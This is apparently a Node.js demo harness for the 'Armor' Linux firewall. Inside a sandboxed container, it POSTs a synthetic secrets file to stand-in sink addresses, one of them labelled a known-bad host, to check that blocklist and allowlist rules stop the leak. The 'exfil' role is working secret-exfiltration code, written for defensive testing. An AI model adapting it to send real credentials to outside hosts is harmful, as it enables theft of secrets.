// Linux firewall — EXFIL DEMO (demo-equivalent of the OroSolu s3 scenario). TEST / STAGING / NOT PRODUCTION.
// RUNS ONLY INSIDE A DISPOSABLE CONTAINER (same isolation as the 108/108 bench, see run-exfil-demo.sh):
//   docker run --rm --pull=never --network none --cap-add NET_ADMIN --cap-add SYS_ADMIN --cap-add NET_RAW \
//     -v <copy of firewall/>:/armor/firewall:ro -v <work>:/work ronin-kali-bench:latest \
//     node /armor/firewall/netns/exfil-demo.mjs --work /work
// It refuses to run unless /.dockerenv exists and it is root. Every namespace it creates lives inside the container's
// own network-less namespace. Nothing on the host (this Mac) is touched: no pf, no host firewall, no host network.
//
// Story: a "host" process (namespace `host`, standing in for the developer machine) reads a SYNTHETIC secrets file and
// POSTs it to several HTTP sinks (namespace `net`). Armor's real Linux adapter (adapters/linux-netfilter.mjs) is
// applied through Armor's real policy store (local-first: no server, no receipt), and real packets are counted:
//   control    no Armor rules                         -> every POST reaches its sink (proves the probes see traffic)
//   baseline   bundled baseline + TEST blocklist feed  -> POST to the blocklisted destination blocked; others reach
//   allowlist  owner-authorized egress allowlist       -> ONLY the allowed CRM sink is reachable; every other
//              (default-deny outbound, rev 2)            destination (blocklisted or merely not allowed) is blocked
//   uninstall  Armor removed                           -> traffic flows again; nothing of Armor is left
// "Reached" is measured at the RECEIVER (sink log + raw-table packet counter in `net`), never from the client alone.
// The sink logs only a marker, a byte count and a sha256 prefix: never the synthetic values.
import { spawn, spawnSync } from 'node:child_process';
import crypto from 'node:crypto';
import fs from 'node:fs';
import http from 'node:http';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const LABEL = 'TEST / STAGING / NOT PRODUCTION';
const SELF = fileURLToPath(import.meta.url);
const FW = path.resolve(path.dirname(SELF), '..');
const args = Object.fromEntries(process.argv.slice(2).reduce((acc, a, i, arr) => (a.startsWith('--') ? [...acc, [a.slice(2), arr[i + 1]]] : acc), []));
const ROLE = args.role || 'main';
const PORT = 8080;

// ---------------- role: sink (runs in netns `net`) ----------------
if (ROLE === 'sink') {
  const addrs = args.addrs.split(','); let up = 0;
  for (const a of addrs) {
    http.createServer((req, res) => {
      const chunks = []; req.on('data', (c) => chunks.push(c));
      req.on('end', () => {
        const body = Buffer.concat(chunks); let names = [];
        try { names = Object.keys(JSON.parse(body.toString('utf8')).secrets ?? {}); } catch { /* not json */ }
        fs.appendFileSync(args.log, `${JSON.stringify({ at: new Date().toISOString(), dst: a, method: req.method, path: req.url, bytes: body.length, sha256_12: crypto.createHash('sha256').update(body).digest('hex').slice(0, 12), secretNames: names })}\n`);
        res.writeHead(200, { 'content-type': 'text/plain' }); res.end('received\n');
      });
    }).listen(PORT, a, () => { if (++up === addrs.length) fs.writeFileSync(args.ready, 'ok'); });
  }
}

// ---------------- role: exfil (runs in netns `host`) ----------------
if (ROLE === 'exfil') {
  const secrets = JSON.parse(fs.readFileSync(args.secrets, 'utf8'));
  const body = JSON.stringify({ marker: 'S3-EXFIL-TEST', secrets });
  const u = new URL(args.url); const t0 = Date.now();
  const req = http.request({ host: u.hostname.replace(/^\[|\]$/g, ''), port: u.port, path: u.pathname, method: 'POST', headers: { 'content-type': 'application/json', 'content-length': Buffer.byteLength(body) }, timeout: 3000 }, (res) => {
    res.resume(); res.on('end', () => process.stdout.write(`${JSON.stringify({ ok: true, status: res.statusCode, ms: Date.now() - t0 })}\n`));
  });
  req.on('timeout', () => req.destroy(Object.assign(new Error('timeout'), { code: 'ETIMEDOUT' })));
  req.on('error', (e) => process.stdout.write(`${JSON.stringify({ ok: false, error: e.code || e.message, ms: Date.now() - t0 })}\n`));
  req.end(body);
}

// ---------------- role: main (container root) ----------------
if (ROLE === 'main') {
  if (!fs.existsSync('/.dockerenv') || process.getuid() !== 0) { console.error('refusing: this demo only runs as root inside a disposable container'); process.exit(2); }
  const { createLinuxNetfilterAdapter } = await import('../adapters/linux-netfilter.mjs');
  const { createPolicyStore } = await import('../policy-store.mjs');
  const { bundledBaseline } = await import('../baseline.mjs');
  const { ensureDeviceKey } = await import('../enrollment.mjs');
  const { PRODUCTION_ISSUER_KEYSET } = await import('../signing.mjs');
  const { decide } = await import('../policy-v2.mjs');
  const { readPrivateJson, writePrivateJson } = await import('../profile-store.mjs');
  const { demoAllowlist, DEMO_SINK_PORT } = await import('./demo-policies.mjs');
  if (DEMO_SINK_PORT !== PORT) throw new Error('demo port mismatch');

  const WORK = args.work || '/work'; const OUT = path.join(WORK, 'out'); const RUN = path.join(WORK, 'run');
  fs.rmSync(RUN, { recursive: true, force: true }); for (const d of [OUT, RUN]) fs.mkdirSync(d, { recursive: true });
  spawnSync('mount', ['-o', 'remount,rw', '/proc/sys']); // per-netns sysctls only (inside this container's mount ns)
  const logLines = []; const say = (s) => { const l = `[${LABEL}] ${s}`; logLines.push(l); process.stdout.write(`${l}\n`); };
  const sh = (cmd, a, { input, check = true } = {}) => { const r = spawnSync(cmd, a, { input, encoding: 'utf8', timeout: 30000 }); if (check && r.status !== 0) throw new Error(`${cmd} ${a.join(' ')}: ${r.stderr}`); return r; };
  const nsx = (ns, cmd, a, o) => sh('ip', ['netns', 'exec', ns, cmd, ...a], o);
  const sleep = (ms) => Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, ms);

  const DEST = {
    crm4: { addr: '198.51.100.10', note: 'the ALLOWED destination (stands in for the CRM / approved API)' },
    crm6: { addr: 'fd00:beef::10', note: 'the ALLOWED destination, IPv6' },
    other4: { addr: '198.51.100.77', note: 'not on any blocklist, but NOT on the owner allowlist' },
    bad4: { addr: '203.0.113.66', note: 'on the TEST blocklist feed (RFC 5737 stand-in for a known-bad host)' },
    bad6: { addr: '2001:db8::66', note: 'on the TEST blocklist feed, IPv6' },
  };
  const urlOf = (a) => `http://${a.includes(':') ? `[${a}]` : a}:${PORT}/exfil`;
  const bg = [];
  const teardown = () => { for (const p of bg.splice(0)) { try { p.kill('SIGKILL'); } catch { /* gone */ } } for (const ns of ['host', 'net']) sh('ip', ['netns', 'del', ns], { check: false }); sleep(200); };

  function topology() {
    teardown();
    for (const ns of ['host', 'net']) {
      sh('ip', ['netns', 'add', ns]);
      for (const k of ['net.ipv6.conf.all.accept_dad=0', 'net.ipv6.conf.default.accept_dad=0', 'net.ipv6.conf.all.disable_ipv6=0', 'net.ipv6.conf.default.disable_ipv6=0']) nsx(ns, 'sysctl', ['-qw', k]);
      nsx(ns, 'ip', ['link', 'set', 'lo', 'up']);
    }
    sh('ip', ['link', 'add', 'host0', 'netns', 'host', 'type', 'veth', 'peer', 'name', 'net0', 'netns', 'net']);
    nsx('host', 'ip', ['addr', 'add', '10.0.0.2/24', 'dev', 'host0']); nsx('host', 'ip', ['-6', 'addr', 'add', 'fd00::2/64', 'dev', 'host0', 'nodad']);
    nsx('net', 'ip', ['addr', 'add', '10.0.0.1/24', 'dev', 'net0']); nsx('net', 'ip', ['-6', 'addr', 'add', 'fd00::1/64', 'dev', 'net0', 'nodad']);
    nsx('host', 'ip', ['link', 'set', 'host0', 'up']); nsx('net', 'ip', ['link', 'set', 'net0', 'up']);
    for (const { addr } of Object.values(DEST)) nsx('net', 'ip', [...(addr.includes(':') ? ['-6'] : []), 'addr', 'add', `${addr}/${addr.includes(':') ? 128 : 32}`, 'dev', 'lo']);
    nsx('host', 'ip', ['route', 'add', 'default', 'via', '10.0.0.1']); nsx('host', 'ip', ['-6', 'route', 'add', 'default', 'via', 'fd00::1']);
    for (const { addr } of Object.values(DEST)) nsx('net', addr.includes(':') ? 'ip6tables' : 'iptables', ['-t', 'raw', '-A', 'PREROUTING', '-d', addr, '-p', 'tcp', '-m', 'comment', '--comment', `cnt:${addr}`]);
    const ready = path.join(RUN, 'sink.ready'); fs.rmSync(ready, { force: true });
    const p = spawn('ip', ['netns', 'exec', 'net', process.execPath, SELF, '--role', 'sink', '--addrs', Object.values(DEST).map((d) => d.addr).join(','), '--log', path.join(RUN, 'sink.jsonl'), '--ready', ready], { stdio: 'ignore' });
    bg.push(p); const t = Date.now(); while (!fs.existsSync(ready)) { if (Date.now() - t > 8000) throw new Error('sink not ready'); sleep(50); }
  }
  const counters = () => {
    const m = {};
    for (const tool of ['iptables-save', 'ip6tables-save']) for (const l of nsx('net', tool, ['-c', '-t', 'raw']).stdout.split('\n')) { const x = /^\[(\d+):\d+\].*--comment "?cnt:([^" ]+)"?/.exec(l); if (x) m[x[2]] = Number(x[1]); }
    return m;
  };
  const sinkLines = () => (fs.existsSync(path.join(RUN, 'sink.jsonl')) ? fs.readFileSync(path.join(RUN, 'sink.jsonl'), 'utf8').trim().split('\n').filter(Boolean).map((l) => JSON.parse(l)) : []);

  // SYNTHETIC secrets (random per run; names mirror the OroSolu .dev.vars, values are never logged).
  const secretsFile = path.join(RUN, 'dev.vars.json');
  fs.writeFileSync(secretsFile, JSON.stringify(Object.fromEntries(['SYNC_TOKEN', 'MIA_MCP_TOKEN', 'ENCRYPTION_KEY', 'CLOVER_WEBHOOK_SECRET', 'VAPID_PRIVATE'].map((k) => [k, `SYNTHETIC-${crypto.randomBytes(12).toString('hex')}`]))), { mode: 0o600 });

  const records = []; let current = null;
  function exfil(phase, key, expected) {
    const d = DEST[key]; const before = counters(); const sBefore = sinkLines().length;
    const r = nsx('host', process.execPath, [SELF, '--role', 'exfil', '--url', urlOf(d.addr), '--secrets', secretsFile], { check: false });
    let client = {}; try { client = JSON.parse(r.stdout.trim().split('\n').pop()); } catch { client = { ok: false, error: `client-crash ${r.stderr.slice(0, 120)}` }; }
    sleep(150);
    const pkts = (counters()[d.addr] || 0) - (before[d.addr] || 0);
    const got = sinkLines().slice(sBefore).filter((l) => l.dst === d.addr);
    const observed = got.length > 0 ? 'reached' : 'blocked';
    const policySays = current ? (decide(current, { direction: 'outbound', family: d.addr.includes(':') ? 6 : 4, protocol: 6, remote: d.addr, remotePort: PORT, ctState: 'new' }).action === 'block' ? 'blocked' : 'reached') : 'reached';
    const rec = { phase, id: `${phase}-${key}`, destination: d.addr, why: d.note, expected, policyDecision: policySays, observed, pass: observed === expected && policySays === expected && (observed === 'reached') === (pkts > 0),
      evidence: { sinkReceived: got.map((l) => ({ bytes: l.bytes, sha256_12: l.sha256_12, secretNames: l.secretNames })), packetsAtReceiver: pkts, client } };
    records.push(rec);
    say(`${rec.pass ? 'PASS' : 'FAIL'} ${phase.padEnd(9)} POST secrets -> ${urlOf(d.addr).padEnd(32)} expected ${expected.padEnd(7)} observed ${observed.padEnd(7)} (receiver packets ${pkts}; client ${client.ok ? `HTTP ${client.status}` : client.error}) — ${d.note}`);
  }
  const execIn = (ns) => (cmd, a, { input } = {}) => { const r = sh('ip', ['netns', 'exec', ns, cmd, ...a], { input, check: false }); return { status: r.status, stdout: r.stdout, stderr: r.stderr }; };

  try {
    say(`env: kernel ${sh('uname', ['-r']).stdout.trim()}, ${sh('iptables', ['--version']).stdout.trim()}, node ${process.version}. Scope: Linux adapter in network namespaces inside a disposable container. NOT this Mac, NOT a real user device.`);
    topology();
    // control
    current = null;
    for (const k of Object.keys(DEST)) exfil('control', k, 'reached');
    // Armor: local-first profile (PRODUCTION key set = no issuer key; no receipt, no server), real adapter in `host`.
    const PROFILE = path.join(RUN, 'profile'); const dev = ensureDeviceKey(PROFILE);
    const store = createPolicyStore({ profileDir: PROFILE, keyset: PRODUCTION_ISSUER_KEYSET, deviceFingerprint: dev.fingerprint });
    const journal = { read: () => readPrivateJson(path.join(PROFILE, 'adapter-journal.json')), write: (o) => writePrivateJson(path.join(PROFILE, 'adapter-journal.json'), o), clear: () => fs.rmSync(path.join(PROFILE, 'adapter-journal.json'), { force: true }) };
    const adapter = createLinuxNetfilterAdapter({ exec: execIn('host'), journal });
    // baseline
    const base = bundledBaseline();
    let u = await store.applyLocal(base, { adapter, healthCheck: async (e) => adapter.verify(e).healthy });
    say(`apply bundled baseline (local-first, no server/receipt): applied=${u.applied} source=${u.source ?? base.source} revision=${u.revisionTag ?? ''} ${u.reason ?? ''}`);
    if (!u.applied) throw new Error(`baseline not applied: ${u.reason}`);
    current = store.lastKnownGood().eff;
    exfil('baseline', 'crm4', 'reached'); exfil('baseline', 'crm6', 'reached'); exfil('baseline', 'other4', 'reached');
    exfil('baseline', 'bad4', 'blocked'); exfil('baseline', 'bad6', 'blocked');
    fs.writeFileSync(path.join(OUT, 'iptables-save-baseline.txt'), nsx('host', 'iptables-save', ['-c', '-t', 'filter']).stdout);
    // owner allowlist: default-deny outbound; only the CRM sink (v4 + v6) and on-link NDP are allowed out.
    const allowlist = demoAllowlist(base);
    u = await store.applyLocal(allowlist, { adapter });
    say(`owner allowlist WITHOUT owner authorization: applied=${u.applied} reason=${u.reason}`);
    records.push({ phase: 'allowlist', id: 'allowlist-needs-owner-authorization', expected: 'owner-authorization-required', observed: u.reason, pass: u.reason === 'owner-authorization-required' });
    u = await store.applyLocal(allowlist, { adapter, ownerAuthorization: { authorizedBy: 'device-owner', method: 'staging-demo-simulated-admin-confirmation (TEST)' }, healthCheck: async (e) => adapter.verify(e).healthy });
    say(`owner allowlist with (simulated, TEST) owner authorization: applied=${u.applied} revision=${u.revisionTag ?? ''} ${u.reason ?? ''}`);
    if (!u.applied) throw new Error(`allowlist not applied: ${u.reason} ${u.detail ?? ''}`);
    current = store.lastKnownGood().eff;
    exfil('allowlist', 'crm4', 'reached'); exfil('allowlist', 'crm6', 'reached');
    exfil('allowlist', 'other4', 'blocked'); exfil('allowlist', 'bad4', 'blocked'); exfil('allowlist', 'bad6', 'blocked');
    fs.writeFileSync(path.join(OUT, 'iptables-save-allowlist.txt'), nsx('host', 'iptables-save', ['-c', '-t', 'filter']).stdout);
    // uninstall
    adapter.remove(); current = null;
    const left = nsx('host', 'iptables-save', ['-t', 'filter']).stdout + nsx('host', 'ip6tables-save', ['-t', 'filter']).stdout;
    records.push({ phase: 'uninstall', id: 'uninstall-removes-all-armor-rules', expected: 'none', observed: /ARMOR-/.test(left) ? 'armor-rules-left' : 'none', pass: !/ARMOR-/.test(left) });
    exfil('uninstall', 'bad4', 'reached');
  } catch (e) {
    say(`HARNESS ERROR ${e.stack}`); records.push({ phase: 'harness', id: 'harness-error', expected: 'no-error', observed: String(e.message).slice(0, 300), pass: false });
  } finally { teardown(); }
  const summary = { label: LABEL, generatedBy: 'firewall/netns/exfil-demo.mjs', scope: 'Linux adapter in Linux network namespaces inside a disposable container. NOT this Mac and NOT a real user device. The macOS firewall is NOT ENFORCED.',
    total: records.length, passed: records.filter((r) => r.pass).length, failed: records.filter((r) => !r.pass).map((r) => r.id), records };
  fs.writeFileSync(path.join(OUT, 'exfil-demo-summary.json'), `${JSON.stringify(summary, null, 1)}\n`);
  say(`RESULT ${summary.failed.length ? 'FAILED' : 'ALL PASS'} ${summary.passed}/${summary.total}`);
  fs.writeFileSync(path.join(OUT, 'exfil-demo.log'), `${logLines.join('\n')}\n`);
  process.exitCode = summary.failed.length ? 1 : 0;
}
